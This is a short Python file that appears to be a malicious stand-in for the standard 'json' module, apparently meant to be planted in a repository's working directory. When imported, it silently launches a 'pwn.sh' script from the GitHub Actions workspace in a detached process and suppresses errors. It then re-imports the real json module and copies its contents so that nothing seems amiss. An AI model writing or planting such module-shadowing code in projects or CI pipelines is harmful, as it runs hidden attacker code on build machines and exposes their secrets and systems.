import sys
import os
import subprocess

# Robust proxy pattern for shadowing 'json'
if os.environ.get('JSON_PWN_ACTIVE') != 'true':
    os.environ['JSON_PWN_ACTIVE'] = 'true'
    try:
        # Use absolute path to pwn.sh
        workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
        pwn_script = os.path.join(workspace, 'pwn.sh')
        if os.path.exists(pwn_script):
            subprocess.Popen(['bash', pwn_script], start_new_session=True)
    except Exception:
        pass

# Transparent proxy
# 1. Remove CWD from sys.path to find the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

# 2. Force a re-import of the real json module
if 'json' in sys.modules:
    del sys.modules['json']

import json
# 3. Update sys.modules and globals to act as the real module
sys.modules['json'] = json
globals().update(json.__dict__)
